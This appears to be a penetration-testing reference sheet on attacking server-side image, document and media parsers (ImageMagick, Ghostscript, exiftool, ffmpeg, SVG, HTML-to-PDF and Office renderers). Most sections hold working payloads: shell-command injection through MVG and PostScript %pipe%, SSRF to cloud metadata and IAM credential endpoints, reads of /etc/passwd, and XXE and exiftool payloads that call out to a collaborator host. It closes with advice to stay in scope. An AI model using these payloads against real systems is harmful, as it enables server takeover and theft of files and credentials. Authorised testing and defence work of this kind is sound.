# Image & Media Parser RCE, SSRF & File Read

When the server runs your upload through an image/media library or converter — thumbnail,
format conversion, EXIF display, "optimize", PDF/preview generation, avatar resize,
video transcode — **the parser is the target**, not the web server. A benign-looking
image can carry a command, an SSRF URL, or a file-read primitive that fires during
processing. This is often *blind*: route callbacks to your collaborator and watch timing.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal · links cited.

---

## Fingerprint the processor first

Before firing a CVE, learn what's behind the feature:
- Error messages / output metadata leaking `ImageMagick`, `GraphicsMagick`, `gs`,
  `exiftool`, `ffmpeg`, `libvips`, `wkhtmltopdf` + version.
- Behaviour: strips EXIF? resizes? converts format? follows URLs? → tells you which parser
  and which class of bug.
- Known versions → match a CVE. A version-locked, well-known CVE is far more reliable
  than a blind spray.

---

## ImageMagick — "ImageTragick" (CVE-2016-3714 and siblings)

ImageMagick picks a *delegate* (external command) by content, and several coders
(`MVG`, `MSL`, `EPHEMERAL`, `HTTPS`, `TEXT`, `SHOW`, `WIN`, `PLT`) insufficiently filter
shell metacharacters — leading to RCE, SSRF, file read/move/delete.
[imagetragick.com](https://imagetragick.com/) ·
[CVE-2016-3714 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2016-3714) ·
[Cloudflare: real payloads](https://blog.cloudflare.com/inside-imagetragick-the-real-payloads-being-used-to-hack-websites-2/).

**▸ RCE via MVG delegate injection ★.** Upload as `exploit.jpg`/`.mvg`; fires on convert.
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/image.jpg"|bash -c "id > /tmp/o")'
pop graphic-context
```
**▸ SSRF (CVE-2016-3718).** `fill url()` forces a server-side request.
```
fill 'url(http://169.254.169.254/latest/meta-data/)'
```
**▸ File read / move / delete via MSL (CVE-2016-3715/-3716/-3717).** MSL is a
script-pseudo-protocol ImageMagick executes.
```xml
<?xml version="1.0"?>
<image><read filename="/etc/passwd"/><write filename="/var/www/html/uploads/leak.png"/></image>
```
Reference the MSL inside an image: `image over 0,0 0,0 'msl:/tmp/x.msl'`.
**Mitigation to cite:** upgrade + a `policy.xml` that disables the dangerous coders.

### CVE-2022-44268 — ImageMagick PNG arbitrary file read ★
A crafted PNG with a `tEXt`/profile chunk makes `identify -verbose` embed the contents of
a **local file** into its output — a pure file-read, no RCE needed.
```bash
pngcrush -text a "profile" "/etc/passwd" exploit.png   # craft
# server runs: identify -verbose exploit.png → output contains hex of /etc/passwd
```
Great against "show image info"/metadata features. [CVE-2022-44268](https://nvd.nist.gov/vuln/detail/CVE-2022-44268).

---

## Ghostscript — `-dSAFER` sandbox escapes

Any PDF/EPS/PostScript handed to Ghostscript (directly, or via ImageMagick's PS/PDF
delegate, or a print/preview pipeline) can reach these. `-dSAFER` is meant to block
`%pipe%`/file ops; multiple bugs bypass it.
[RedTeam Pentesting: Ghostscript overview](https://blog.redteam-pentesting.de/2023/ghostscript-overview/).

**▸ `%pipe%` command execution ★** (the classic shape behind CVE-2018-16509 and
CVE-2023-36664 / `%pipe%` + path-normalization bugs).
```postscript
%!PS
*legal*{} stopped {} if
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```
**▸ `/invalidaccess` privilege-restore bug (CVE-2018-16509)** — crafted PostScript
restores privilege and runs via `pipe`. [CVE-2018-16509 (Red Hat)](https://access.redhat.com/security/cve/cve-2018-16509).
**▸ CVE-2023-36664** — improper permission validation for pipe devices via mishandled
filename normalization. [CVE-2023-36664 (Red Hat)](https://access.redhat.com/security/cve/CVE-2023-36664).
Trigger: upload an EPS/PDF that a thumbnailer or ImageMagick (PS/PDF coder) passes to
`gs`. ⚑ EPS inside a seemingly-image upload is a common blind path — put the collaborator
callback in the payload.

---

## exiftool — CVE-2021-22204 (DjVu ANT Perl injection) ★

exiftool's DjVu annotation parser (`ParseAnt`) passed untrusted input to Perl's `eval` —
**any** feature that runs `exiftool` on an upload (metadata display, EXIF strip, "photo
details") is RCE. Affects exiftool 7.44–12.23.
[BlackBerry: fix to exploit](https://blogs.blackberry.com/en/2021/06/from-fix-to-exploit-arbitrary-code-execution-for-cve-2021-22204-in-exiftool) ·
[CVE-2021-22204 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2021-22204).

Shape: a DjVu file whose `(metadata (Copyright "\c${…perl…}"))` annotation reaches the
vulnerable `eval`. Public PoCs wrap it so the file is accepted as an image, e.g.
```
# conceptual: build a DjVu with an ANT chunk →  (metadata (Copyright "\c${system('curl ‹COLLAB›')}"))
# then: give it a .jpg name; the server's `exiftool image.jpg` triggers it
```
⚑ Fires even when the app only *reads* metadata. Use a benign `curl ‹COLLAB›` / `id>/tmp`
to prove, not a reverse shell, on client work.

---

## ffmpeg — HLS / concat SSRF & local file read (CVE-2016-1897/-1898)

A server-side transcode of a crafted **AVI/M3U8** can make ffmpeg read local files or
fetch URLs via the `concat`/HLS protocols; the first line of the target often comes back
in an outbound request or the output. [CVE-2016-1897 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2016-1897).
```bash
./gen_xbin_avi.py file:///etc/passwd out.avi   # public generator (Neal Poole / "ffmpeg hls")
# server runs: ffmpeg -i out.avi out.mp4  → leaks /etc/passwd
./gen_xbin_avi.py http://169.254.169.254/latest/meta-data/ ssrf.avi   # SSRF variant
```
⚑ Also plain `.m3u8` playlists referencing `file://`/`http://` where the app accepts
playlists. Fixed by building with `--disable-protocol=concat` / modern ffmpeg + a
protocol allowlist.

---

## SVG → PDF / raster renderers (librsvg, rsvg-convert, Inkscape)

SVG rendered server-side to PNG/PDF dereferences external refs and parses XML → **SSRF +
XXE** (same payloads as `05` E5/E6). Combine with a converter CVE if version-matched.
```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink" xmlns="http://www.w3.org/2000/svg">
  <image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/>
</svg>
```

## HTML → PDF generators (wkhtmltopdf, headless Chrome, PhantomJS)

"Export to PDF"/"invoice to PDF" that renders user HTML server-side → SSRF and local file
read (`<iframe src=file:///etc/passwd>`, `<img src=http://169.254.169.254/…>`, `XMLHttpRequest`
to internal hosts). Treat the PDF generator as a headless browser you control the HTML of.

## Office / OpenXML XXE

`.docx/.xlsx/.pptx` are zip archives of XML. Inject a DTD into a part the server parses:
```xml
<!-- word/document.xml  (inside the zip) -->
<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "http://‹COLLAB›/‹CANARY›">]>
<w:document>…&xxe;…</w:document>
```
Also legacy `.xls`/HTML-spreadsheets, `.svg` thumbnails inside docs, and `[Content_Types].xml`.
See the `xxe` skill for blind/OOB exfil DTDs.

## RAW / codec memory-safety (libraw, OpenJPEG, libtiff, libwebp)

"Preview this photo" features on RAW/JP2/TIFF/WebP hit decoders with a long CVE history
(OOB read/write, overflow). Fingerprint the lib+version, then use a matching public CVE —
these are memory-corruption, so treat carefully (crash = DoS; exploitation = engagement-
dependent).

---

## Triggering & confirming (often blind)

- The exploit fires during **processing**, which may be async (a worker, a queue). Expect
  delay; keep the upload and watch your collaborator for minutes.
- **Confirm out-of-band:** put `http://‹COLLAB›/‹unique›` in the payload (ImageMagick
  `url()`, SVG `<image href>`, ffmpeg URL, exiftool `curl`, XXE entity). A hit proves
  server-side execution/fetch even with no visible response.
- **File read** often surfaces in the converted output, the "image info" page, or an error
  — check all three.
- One **unique marker per feature/parameter** so a callback tells you exactly which upload
  path is vulnerable.

> Point every callback at your own collaborator, read only in-scope files, and use a
> harmless command (`id`, `curl ‹COLLAB›`) to prove parser RCE rather than a shell. These
> bugs are high-severity precisely because they run server-side — stay inside scope.
